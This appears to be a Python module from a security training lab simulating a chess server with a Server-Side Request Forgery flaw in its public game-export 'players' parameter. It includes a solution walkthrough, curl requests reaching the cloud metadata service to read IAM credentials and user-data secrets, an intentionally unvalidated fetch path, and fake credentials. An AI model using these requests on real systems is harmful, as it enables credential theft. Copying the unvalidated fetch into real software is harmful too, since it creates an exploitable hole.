"""Gambitfish - free online chess server with a public export API."""

import core
from core import esc, html_resp, text_resp, json_resp, redirect, now, ago

KEY = "gambitfish"
NAME = "Gambitfish"
PORT = 8307
THEME = "gambit"
SERVER = "Play/2.9.x"
TAGLINE = "chess server - SSRF sink hiding in a non-URL-shaped parameter"
COOKIE = "gf_sess"

SOLUTION = {
    "title": "A public, unauthenticated export endpoint passes its 'players' parameter "
             "straight to the HTTP client, and echoes back what it could not parse.",
    "severity": "critical",
    "cwe": "CWE-918 Server-Side Request Forgery",
    "source": "https://hackerone.com/reports/3165242",
    "accounts": [("kaspar@mailbox.test", "Member - not needed for the bug")],
    "root_cause":
        "<p>Tournament organisers export games with the players' real names substituted "
        "for their site handles. Rather than upload a mapping, they host a text file and "
        "pass its URL as <code>players</code>. The export handler reads the parameter, "
        "hands it to the HTTP client, and parses whatever comes back.</p>"
        "<p>Nothing validates it. Not the scheme, not the host, not the address it "
        "resolves to. The endpoint needs no session, so this is reachable by anyone with "
        "the URL - and because the site is popular and its egress addresses are "
        "well-known, it also makes a convenient way to hit third parties from somebody "
        "else's reputation.</p>"
        "<p>The parameter name is the reason it survived review. Everyone greps for "
        "<code>url</code>, <code>uri</code>, <code>src</code>, <code>redirect</code>, "
        "<code>callback</code>, <code>image</code>. Nobody greps for "
        "<code>players</code>.</p>",
    "code":
        "// The site publishes its own source at /source. Three files carry the sink.\n"
        "\n"
        "// app/controllers/Game.scala\n"
        "val config = GameApiV2.OneConfig(\n"
        "  format     = GameApiV2.Format.byRequest,\n"
        "  imported   = getBool(\"imported\"),\n"
        "  flags      = requestPgnFlags(extended = true),\n"
        "  playerFile = get(\"players\")        // straight off the query string\n"
        ")\n"
        "\n"
        "// modules/api/src/main/GameApiV2.scala\n"
        "realPlayers <- config.playerFile.so(realPlayerApi.apply)\n"
        "\n"
        "// modules/web/src/main/RealPlayer.scala\n"
        "def apply(url: String): Fu[Option[RealPlayers]] = cache.get(url)\n"
        "  ...\n"
        "  ws.url(url).withRequestTimeout(3.seconds).get()   // <-- no validation at all\n"
        "\n"
        "// and the parse loop hands unrecognised lines back to the caller,\n"
        "// which is what turns a blind sink into a readable one.",
    "steps": [
        "The footer says the site is free software and links to <code>/source</code>. "
        "That is the whole reason this bug was findable: when the target is open source "
        "you do not have to guess where the server-side fetches are, you can go and read "
        "them. Start there, not in the browser.",
        "Grep the tree for the calls that reach the network - <code>ws.url</code>, "
        "<code>WSClient</code>, <code>http</code>. "
        "<code>modules/web/src/main/RealPlayer.scala</code> has "
        "<code>ws.url(url).withRequestTimeout(3.seconds).get()</code> with no validation "
        "in front of it. Now work backwards to find who controls <code>url</code>.",
        "<code>RealPlayerApi.apply</code> is called from "
        "<code>modules/api/src/main/GameApiV2.scala</code> as "
        "<code>config.playerFile.so(realPlayerApi.apply)</code>, and "
        "<code>playerFile</code> is set in <code>app/controllers/Game.scala</code> to "
        "<code>get(\"players\")</code> - a raw query parameter. The controller is an "
        "<code>Anon:</code> action, so no session is involved. That is the finding, "
        "before you have sent a single request.",
        "Now corroborate it against the running site. <code>/api</code> documents "
        "<code>players</code> as \"URL of a text file mapping player identifiers to real "
        "names\" on three separate endpoints. A parameter documented as taking a URL, "
        "unauthenticated - it just is not spelled <code>url</code>, which is why "
        "scanners and parameter wordlists never found it.",
        "Export any game normally first so you know what good output looks like: "
        "<code>/game/export/hK2mQ9dp</code> returns PGN with "
        "<code>[White \"kaspar\"]</code>.",
        "Now point <code>players</code> at your listener: "
        "<code>/game/export/hK2mQ9dp?players=http://&lt;id&gt;.oast.pingwire.test/n.txt</code>. "
        "The HTTP interaction lands on Pingwire. Note that you sent no cookie - the "
        "endpoint is public.",
        "Check whether anything comes back. Set the listener body to a line that will "
        "not parse and export again: the PGN carries "
        "<code>{ players file: unparsed line \"...\" }</code>. The parser is telling you "
        "what it read. That turns a blind sink into a readable one.",
        "Aim it at the metadata service: "
        "<code>?players=http://169.254.169.254/latest/meta-data/</code>. The index comes "
        "back one line per PGN comment, because none of it looks like a name mapping.",
        "Walk down to "
        "<code>/latest/meta-data/iam/security-credentials/gambitfish-web</code>. The JSON "
        "arrives inside the comments, credentials and all. Finish by trying the same "
        "parameter on the other two documented endpoints - "
        "<code>/api/games/user/{name}</code> and <code>/api/games/export/_ids</code> - "
        "they share the handler and are equally exposed.",
    ],
    "requests": [
        ("Read the source the way the reporter did",
         "curl -s http://127.0.0.1.nip.io:8307/source\n"
         "curl -s http://127.0.0.1.nip.io:8307/source/modules/web/src/main/"
         "RealPlayer.scala\n"
         "curl -s http://127.0.0.1.nip.io:8307/source/app/controllers/Game.scala"),
        ("Normal export",
         "GET /game/export/hK2mQ9dp HTTP/1.1\nHost: 127.0.0.1.nip.io:8307"),
        ("Out-of-band proof, no session",
         "GET /game/export/hK2mQ9dp?players=http://YOURID.oast.pingwire.test/names.txt"
         " HTTP/1.1\nHost: 127.0.0.1.nip.io:8307"),
        ("Metadata index through the parse error",
         "curl -s 'http://127.0.0.1.nip.io:8307/game/export/hK2mQ9dp?players="
         "http://169.254.169.254/latest/meta-data/'"),
        ("Credentials",
         "curl -s 'http://127.0.0.1.nip.io:8307/game/export/hK2mQ9dp?players="
         "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
         "gambitfish-web'"),
        ("Same sink, other endpoints",
         "curl -s 'http://127.0.0.1.nip.io:8307/api/games/user/kaspar?players="
         "http://169.254.169.254/latest/user-data'"),
    ],
    "impact":
        "<p>Unauthenticated, readable SSRF on a public endpoint. Instance metadata "
        "yields the role the web tier runs as; user-data yields the database URL and the "
        "session signing key. The endpoint also makes the site a free, high-reputation "
        "request relay - useful for reaching third parties that allowlist its egress "
        "addresses, and for hiding the origin of scans.</p>",
    "fix":
        "<p>The patched build validates before fetching: https only, host must be on the "
        "tournament-assets allowlist, resolved address must not be in a reserved range, "
        "and the response must be small and plain text. The parser also stops quoting "
        "unparsed input back into the PGN - a fetch you cannot read is worth much less "
        "than one you can, and there was never a reason to echo it.</p>",
}

CREDS = {
    "Code": "Success", "Type": "AWS-HMAC",
    "AccessKeyId": "ASIAEXAMPLEKPNXR84LZD",
    "SecretAccessKey": "mZ4pKdEy7WsUaH1iOjGn6QtRzXbYq2NfR8xLc0Bv",
    "Token": "IQoJb3JpZ2luX2VjEJcaCWV1LXdlc3QtMSJHMEUCIQC8tXmR9pLwKzN2vBq",
    "Expiration": "2026-08-18T14:07:38Z",
}

USER_DATA = """#!/bin/bash
export MONGO_URI="mongodb://gf_rw:Zq7-Rm2Kx9Lp@db-prod.gambitfish.internal:27017/lila"
export SESSION_SECRET="gfs_2c7d5e19a4b18f21c04d93de4f61b0aa"
export MAILER_KEY="SG.4Rm9KpQ2Xz7TlNv8BdKc"
/opt/gambitfish/bin/lila -Dconfig.file=/etc/gambitfish/prod.conf &
"""

NET = {
    "hosts": {"assets.gambitfish.org": "151.101.1.229"},
    "services": {
        "169.254.169.254:80": core.aws_imds("gambitfish-web", CREDS, USER_DATA, {
            "/latest/meta-data/instance-id": "i-0c93da250f684b1e7",
            "/latest/meta-data/hostname": "ip-10-2-14-9.eu-west-1.compute.internal",
            "/latest/meta-data/local-ipv4": "10.2.14.9",
        }),
        "151.101.1.229:443": core.static_service({
            "/tournaments/names/berlin-open.txt":
                "w=Kaspar Lindqvist\nb=Nadia Boulos\n",
        }, not_found_body="NoSuchKey"),
    },
}

ALLOWED_ASSETS = ("assets.gambitfish.org",)


def real_players(url):
    """Fetch and parse a name-mapping file. Returns (mapping, notes)."""
    if not url:
        return {}, []

    if core.fixed(KEY):
        scheme, host, port, path = core.split_url(url)
        if scheme != "https" or host not in ALLOWED_ASSETS:
            return {}, ["players file rejected: host not permitted"]
        try:
            ip = core.canon_ip(host) or core.resolve(host, NET)
        except core.DNSError:
            return {}, ["players file rejected: host does not resolve"]
        if core.is_private(ip):
            return {}, ["players file rejected: host not permitted"]
        f = core.vfetch(url, NET, timeout=3.0, source=NAME, pin=ip,
                        allow_schemes=("https",))
        if f.error or not f.ok:
            return {}, ["players file could not be read"]
        mapping = {}
        for line in f.body.splitlines()[:64]:
            if "=" in line:
                k, _, v = line.partition("=")
                mapping[k.strip().lower()] = v.strip()[:60]
        # patched: nothing unparsed is quoted back to the caller
        return mapping, []

    # shipped build - whatever you name is what gets fetched
    f = core.vfetch(url, NET, timeout=3.0, source=NAME,
                    headers={"user-agent": "gambitfish-realplayer/1.0"})
    if f.error:
        return {}, ["players file: " + (f.detail or f.error)]
    mapping, notes = {}, []
    for line in f.body.splitlines()[:64]:
        line = line.rstrip()
        if not line:
            continue
        if "=" in line and len(line.split("=", 1)[0].strip()) <= 3:
            k, _, v = line.partition("=")
            mapping[k.strip().lower()] = v.strip()[:60]
        else:
            notes.append("players file: unparsed line \"%s\"" % line[:180])
    return mapping, notes[:40]


def pgn_for(game, players):
    mapping, notes = real_players(players)
    white = mapping.get("w", game["white"])
    black = mapping.get("b", game["black"])
    head = ("[Event \"%s\"]\n[Site \"https://gambitfish.org/%s\"]\n[Date \"%s\"]\n"
            "[White \"%s\"]\n[Black \"%s\"]\n[Result \"%s\"]\n"
            "[WhiteElo \"%d\"]\n[BlackElo \"%d\"]\n[TimeControl \"%s\"]\n"
            "[Termination \"%s\"]\n"
            % (game["event"], game["id"], core.short_date(game["at"]), white, black,
               game["result"], game["welo"], game["belo"], game["tc"], game["term"]))
    body = "".join("{ %s }\n" % n for n in notes)
    return head + "\n" + body + game["moves"] + " " + game["result"] + "\n"


def seed():
    t = now()
    return {
        "users": {"kaspar@mailbox.test": {
            "id": "u_kaspar", "name": "Kaspar Lindqvist", "email": "kaspar@mailbox.test",
            "pw": core.PASSWORD, "handle": "kaspar", "rating": 2114,
            "joined": t - 900 * 86400}},
        "games": {
            "hK2mQ9dp": {"id": "hK2mQ9dp", "white": "kaspar", "black": "nadia_b",
                         "result": "1-0", "welo": 2114, "belo": 2088, "tc": "300+3",
                         "event": "Berlin Open, round 4", "term": "Normal",
                         "at": t - 2 * 86400,
                         "moves": "1. e4 c5 2. Nf3 d6 3. d4 cxd4 4. Nxd4 Nf6 5. Nc3 a6 "
                                  "6. Be3 e5 7. Nb3 Be6 8. f3 Be7 9. Qd2 O-O 10. O-O-O"},
            "Ry8vTc1w": {"id": "Ry8vTc1w", "white": "mkowalczyk", "black": "kaspar",
                         "result": "1/2-1/2", "welo": 2201, "belo": 2114, "tc": "600+0",
                         "event": "Casual rapid", "term": "Normal", "at": t - 5 * 86400,
                         "moves": "1. d4 Nf6 2. c4 e6 3. Nf3 d5 4. Nc3 Be7 5. Bg5 h6 "
                                  "6. Bh4 O-O 7. e3 b6"},
            "Qw3nLp7a": {"id": "Qw3nLp7a", "white": "kaspar", "black": "sipho_m",
                         "result": "0-1", "welo": 2114, "belo": 2149, "tc": "180+2",
                         "event": "Blitz arena", "term": "Time forfeit",
                         "at": t - 9 * 86400,
                         "moves": "1. c4 e5 2. Nc3 Nf6 3. Nf3 Nc6 4. g3 d5 5. cxd5 Nxd5"},
        },
        "leaders": [("mkowalczyk", 2201), ("sipho_m", 2149), ("kaspar", 2114),
                    ("nadia_b", 2088), ("j_lind", 2041), ("a_sokolova", 1998)],
    }


def _db():
    return core.db(KEY)


def _me(req):
    uid = core.session_uid(req, KEY, COOKIE)
    return _db()["users"].get(uid) if uid else None


# ------------------------------------------------------------------- source
#
# Gambitfish is open source, so the server it runs is also the server that
# publishes its own code.

REPO = {
    "app/controllers/Game.scala": """package controllers

import play.api.mvc.*
import lila.app.{ *, given }
import lila.api.GameApiV2

final class Game(env: Env, apiC: => Api) extends LilaController(env):

  def exportOne(id: GameId) = Anon:
    exportGame(id)

  private def exportGame(id: GameId)(using Context): Fu[Result] =
    env.round.proxyRepo.gameIfPresent(id).orElse(env.game.gameRepo.game(id)).flatMap:
      case None => notFoundText()
      case Some(game) =>
        val config = GameApiV2.OneConfig(
          format = GameApiV2.Format.byRequest,
          imported = getBool("imported"),
          flags = requestPgnFlags(extended = true),
          playerFile = get("players")
        )
        env.api.gameApiV2.exportOne(game, config).flatMap { content =>
          env.api.gameApiV2.filename(game, config.format).map { filename =>
            Ok(content).asAttachmentStream(filename)
          }
        }
""",
    "modules/api/src/main/GameApiV2.scala": """package lila.api

final class GameApiV2(
    realPlayerApi: RealPlayerApi,
    ...
)(using Executor):

  case class OneConfig(
      format: Format,
      imported: Boolean,
      flags: WithFlags,
      playerFile: Option[String]
  )

  def exportOne(game: Game, config: OneConfig): Fu[String] =
    game.pgnImport.ifTrue(config.imported) match
      case Some(imported) => fuccess(imported.pgn.value)
      case None =>
        for
          initialFen  <- gameRepo.initialFen(game)
          analysis    <- config.flags.requiresAnalysis.so(analysisRepo.byGame(game))
          realPlayers <- config.playerFile.so(realPlayerApi.apply)
          export      <- format match
            case Format.JSON => toJson(game, initialFen, analysis, config.flags, realPlayers)
            case Format.PGN  => pgnDump(game, initialFen, analysis, config.flags, realPlayers)
        yield export
""",
    "modules/web/src/main/RealPlayer.scala": """package lila.web

import play.api.libs.ws.StandaloneWSClient
import play.api.libs.ws.DefaultBodyReadables.*

case class RealPlayer(name: String, rating: Option[Int])

case class RealPlayers(players: Map[UserId, RealPlayer]):
  def update(game: Game, color: Color): Player = ...

final class RealPlayerApi(cacheApi: lila.memo.CacheApi, ws: StandaloneWSClient)(using
    Executor
):

  def apply(url: String): Fu[Option[RealPlayers]] = cache.get(url)

  private val cache = cacheApi[String, Option[RealPlayers]](64, "api.realPlayer"):
    _.expireAfterWrite(10 minutes).buildAsyncFuture: url =>
      ws.url(url)
        .withRequestTimeout(3.seconds)
        .get()
        .map: res =>
          RealPlayers(res.body[String].linesIterator.take(64).flatMap { line =>
            line.split(' ').map(_.trim) match
              case Array(id, name)         => Some(UserId(id) -> RealPlayer(name, none))
              case Array(id, name, rating) => Some(UserId(id) -> RealPlayer(name, rating.toIntOption))
              case _                       => None
          }.toMap).some
        .recover { case _: Exception => none }
""",
    "README.md": """# Gambitfish

A free, open source chess server. Play, watch, analyse and export.

  sbt run                  # development server on :9663
  sbt "project api" test   # module tests

The public HTTP API is documented at /api. Everything the site does is
available through it and none of it requires a token.

Licensed under the AGPL v3.
""",
}

REPO_TREE = [
    ("app/controllers/Game.scala", "4.1 KB", "exportOne, exportByUser, exportByIds"),
    ("modules/api/src/main/GameApiV2.scala", "11.8 KB", "PGN and JSON export pipeline"),
    ("modules/web/src/main/RealPlayer.scala", "2.2 KB", "tournament real-name mapping"),
    ("README.md", "0.4 KB", "build and run"),
]


HEAD = """<style>
.gf-top{border-bottom:1px solid var(--border);padding:0 26px;height:58px;display:flex;
 align-items:center;gap:22px;background:#fffdf8}
.gf-b{font-family:Georgia,serif;font-weight:700;font-size:21px;letter-spacing:-.01em}
.gf-b span{color:#7a5c3e}
.gf-top a{color:#5b4a35;font-size:14px}
.gf-top a.on{color:#2b2318;font-weight:600;text-decoration:none}
.board{display:grid;grid-template-columns:repeat(8,1fr);width:220px;
 border:1px solid #c9b99e}
.board i{aspect-ratio:1;display:block}
.board i.l{background:#f0d9b5}
.board i.d{background:#b58863}
.gf-pgn{background:#fffdf8;border:1px solid var(--border);padding:13px 15px;
 font-family:'JetBrains Mono',monospace;font-size:12px;white-space:pre-wrap;
 max-height:320px;overflow:auto}
.gf-foot{border-top:1px solid var(--border);margin:40px 0 0;padding:16px 26px;
 font-size:12.5px;color:var(--muted);display:flex;gap:16px;flex-wrap:wrap}
.gf-src{background:#22201b;color:#e8e2d6;border:1px solid #3a352c;padding:14px 16px;
 font-family:'JetBrains Mono',monospace;font-size:12px;white-space:pre;
 overflow-x:auto;line-height:1.55}
.gf-tree td{padding:7px 14px;font-family:'JetBrains Mono',monospace;font-size:12.5px}
</style>"""


def _shell(me, active, title, inner):
    nav = [("/", "Home"), ("/games", "Games"), ("/leaderboard", "Leaderboard"),
           ("/api", "API")]
    links = "".join("<a class=\"" + ("on" if h == active else "") + "\" href=\"" + h
                    + "\">" + l + "</a>" for h, l in nav)
    right = (("<span class=\"small\">" + esc(me["handle"]) + " (" + str(me["rating"])
              + ")</span><a class=\"small\" href=\"/logout\">Sign out</a>") if me
             else "<a class=\"small\" href=\"/login\">Sign in</a>")
    body = ("<div class=\"gf-top\"><span class=\"gf-b\">Gambit<span>fish</span></span>"
            + links + "<div class=\"grow\"></div>" + right + "</div>"
            "<div class=\"wrap\">" + inner + "</div>"
            "<div class=\"gf-foot\"><span>Gambitfish is free software, AGPL v3.</span>"
            "<a href=\"/source\">Source</a><a href=\"/api\">API</a>"
            "<a href=\"/source/README.md\">Contributing</a>"
            "<span>Running 3.42.1</span></div>")
    return html_resp(core.page(_M, title + " - " + NAME, body, HEAD))


def _login(err=""):
    body = ("<div class=\"narrow\"><div style=\"text-align:center;margin:0 0 18px\">"
            "<div class=\"gf-b\" style=\"font-size:28px\">Gambit<span>fish</span></div>"
            "<div class=\"small\">Free chess, no accounts required to watch</div></div>"
            + ("<div class=\"alert err\">" + esc(err) + "</div>" if err else "") +
            "<div class=\"card\"><div class=\"card-b\"><form method=\"post\">"
            "<div class=\"field\"><label>Email</label>"
            "<input class=\"input\" name=\"email\" autofocus></div>"
            "<div class=\"field\"><label>Password</label>"
            "<input class=\"input\" type=\"password\" name=\"password\"></div>"
            "<button class=\"btn wide\">Sign in</button></form></div></div></div>")
    return html_resp(core.page(_M, "Sign in - " + NAME, body, HEAD))


API_DOC = [
    ("GET", "/game/export/{gameId}",
     "Export one game as PGN.",
     [("players", "URL of a text file mapping player identifiers to real names. "
                  "Lines look like <code>w=Real Name</code>. Used by tournament "
                  "organisers who publish under legal names."),
      ("clocks", "Include clock comments. Default true."),
      ("evals", "Include engine evaluations where available.")]),
    ("GET", "/api/games/user/{username}",
     "Export all games for one player, newest first.",
     [("players", "As above."), ("max", "Limit the number of games returned."),
      ("since", "Unix timestamp in milliseconds.")]),
    ("GET", "/api/games/export/_ids",
     "Export several games by id.",
     [("players", "As above.")]),
]


def handle(req):
    db, p = _db(), req.path
    me = _me(req)

    # Export endpoints are public: no session is required.
    if p.startswith("/game/export/"):
        gid = p[len("/game/export/"):].strip("/")
        g = db["games"].get(gid)
        if not g:
            return text_resp("game not found\n", 404)
        return text_resp(pgn_for(g, req.q("players")),
                         ctype="application/x-chess-pgn; charset=utf-8")

    if p.startswith("/api/games/user/"):
        handle_name = p[len("/api/games/user/"):].strip("/")
        gs = [g for g in db["games"].values()
              if handle_name in (g["white"], g["black"])]
        if not gs:
            return text_resp("no games\n", 404)
        out = "\n\n".join(pgn_for(g, req.q("players")) for g in gs)
        return text_resp(out, ctype="application/x-chess-pgn; charset=utf-8")

    if p == "/api/games/export/_ids":
        ids = [i.strip() for i in (req.q("ids") or req.text).split(",") if i.strip()]
        gs = [db["games"][i] for i in ids if i in db["games"]] or list(db["games"].values())
        out = "\n\n".join(pgn_for(g, req.q("players")) for g in gs)
        return text_resp(out, ctype="application/x-chess-pgn; charset=utf-8")

    if p == "/login":
        if req.method == "GET":
            return redirect("/") if me else _login()
        u = db["users"].get(req.f("email", "").strip().lower())
        if not u or u["pw"] != req.f("password"):
            return _login("Invalid username or password.")
        return core.start_session(redirect("/"), KEY, u["email"], COOKIE)

    if p == "/logout":
        return core.end_session(req, redirect("/"), COOKIE)

    if p == "/source" or p == "/source/":
        rows = "".join("<tr><td><a href=\"/source/" + esc(f) + "\">" + esc(f) + "</a></td>"
                       "<td class=\"small\">" + esc(size) + "</td>"
                       "<td class=\"small\">" + esc(note) + "</td></tr>"
                       for f, size, note in REPO_TREE)
        inner = ("<h1>Source</h1>"
                 "<p class=\"small\">gambitfish/gambitfish at <span class=\"mono\">"
                 "master</span> &middot; AGPL v3 &middot; "
                 "<span class=\"mono\">git clone https://gambitfish.org/gambitfish.git"
                 "</span></p>"
                 "<div class=\"card\"><table class=\"gf-tree\">"
                 "<tr><th>Path</th><th>Size</th><th>Contains</th></tr>"
                 + rows + "</table></div>")
        return _shell(me, "/source", "Source", inner)

    if p.startswith("/source/"):
        f = p[len("/source/"):]
        src = REPO.get(f)
        if src is None:
            return None
        inner = ("<h1 class=\"mono\" style=\"font-size:17px\">" + esc(f) + "</h1>"
                 "<p class=\"small\"><a href=\"/source\">&larr; Source</a> &middot; "
                 + str(len(src.splitlines())) + " lines</p>"
                 "<div class=\"gf-src\">" + esc(src) + "</div>")
        return _shell(me, "/source", f, inner)

    if p == "/api":
        secs = []
        for method, path, desc, params in API_DOC:
            rows = "".join("<tr><td class=\"mono\">" + esc(n) + "</td><td>" + d
                           + "</td></tr>" for n, d in params)
            secs.append("<div class=\"card\"><div class=\"card-h\">"
                        "<span class=\"badge info\">" + method + "</span>"
                        "<span class=\"mono\">" + esc(path) + "</span></div>"
                        "<div class=\"card-b\"><p class=\"small\">" + esc(desc) + "</p>"
                        "<table><tr><th>Parameter</th><th>Meaning</th></tr>" + rows
                        + "</table></div></div>")
        inner = ("<h1>API</h1><p class=\"small\">Everything here is public and needs no "
                 "token. Please keep to 20 requests per second.</p>" + "".join(secs))
        return _shell(me, "/api", "API", inner)

    if p == "/games":
        rows = "".join("<tr><td class=\"mono\"><a href=\"/game/" + esc(g["id"]) + "\">"
                       + esc(g["id"]) + "</a></td><td>" + esc(g["white"]) + " vs "
                       + esc(g["black"]) + "</td><td>" + esc(g["result"]) + "</td>"
                       "<td class=\"small\">" + esc(g["event"]) + "</td>"
                       "<td class=\"small\">" + ago(g["at"]) + "</td></tr>"
                       for g in db["games"].values())
        inner = ("<h1>Recent games</h1><div class=\"card\"><table>"
                 "<tr><th>Id</th><th>Players</th><th>Result</th><th>Event</th>"
                 "<th>Played</th></tr>" + rows + "</table></div>")
        return _shell(me, "/games", "Games", inner)

    if p.startswith("/game/"):
        g = db["games"].get(p[len("/game/"):].strip("/"))
        if not g:
            return None
        squares = "".join("<i class=\"" + ("l" if (i // 8 + i) % 2 == 0 else "d")
                          + "\"></i>" for i in range(64))
        inner = ("<h1>" + esc(g["white"]) + " vs " + esc(g["black"]) + "</h1>"
                 "<p class=\"small\">" + esc(g["event"]) + " &middot; " + esc(g["tc"])
                 + " &middot; " + esc(g["term"]) + "</p>"
                 "<div class=\"grid g2\"><div class=\"card\"><div class=\"card-b\">"
                 "<div class=\"board\">" + squares + "</div></div></div>"
                 "<div class=\"card\"><div class=\"card-h\">PGN</div>"
                 "<div class=\"card-b\"><div class=\"gf-pgn\">"
                 + esc(pgn_for(g, "")) + "</div>"
                 "<p class=\"tiny\" style=\"margin-top:10px\">"
                 "<a href=\"/game/export/" + esc(g["id"]) + "\">Download PGN</a> "
                 "&middot; <a href=\"/api\">Export API</a></p></div></div></div>")
        return _shell(me, "/games", g["id"], inner)

    if p == "/leaderboard":
        rows = "".join("<tr><td>" + str(i + 1) + "</td><td class=\"mono\">" + esc(h)
                       + "</td><td class=\"right\"><b>" + str(r) + "</b></td></tr>"
                       for i, (h, r) in enumerate(db["leaders"]))
        inner = ("<h1>Leaderboard</h1><div class=\"card\"><table>"
                 "<tr><th>#</th><th>Player</th><th class=\"right\">Rating</th></tr>"
                 + rows + "</table></div>")
        return _shell(me, "/leaderboard", "Leaderboard", inner)

    if p == "/":
        squares = "".join("<i class=\"" + ("l" if (i // 8 + i) % 2 == 0 else "d")
                          + "\"></i>" for i in range(64))
        inner = ("<div class=\"grid g2\"><div>"
                 "<h1>Play chess. No adverts, no accounts needed to watch.</h1>"
                 "<p class=\"small\">Gambitfish is free and open source. "
                 "1,204 games in progress right now.</p>"
                 "<p><a class=\"btn\" href=\"/games\">Watch a game</a></p>"
                 "<p class=\"tiny\">Developers: everything on the site is available "
                 "through the <a href=\"/api\">public API</a>, and the server that "
                 "runs it is <a href=\"/source\">open source</a>.</p></div>"
                 "<div class=\"board\" style=\"width:260px;justify-self:end\">"
                 + squares + "</div></div>")
        return _shell(me, "/", "Home", inner)

    return None


class _M:
    KEY = KEY
    NAME = NAME
    THEME = THEME
    PORT = PORT
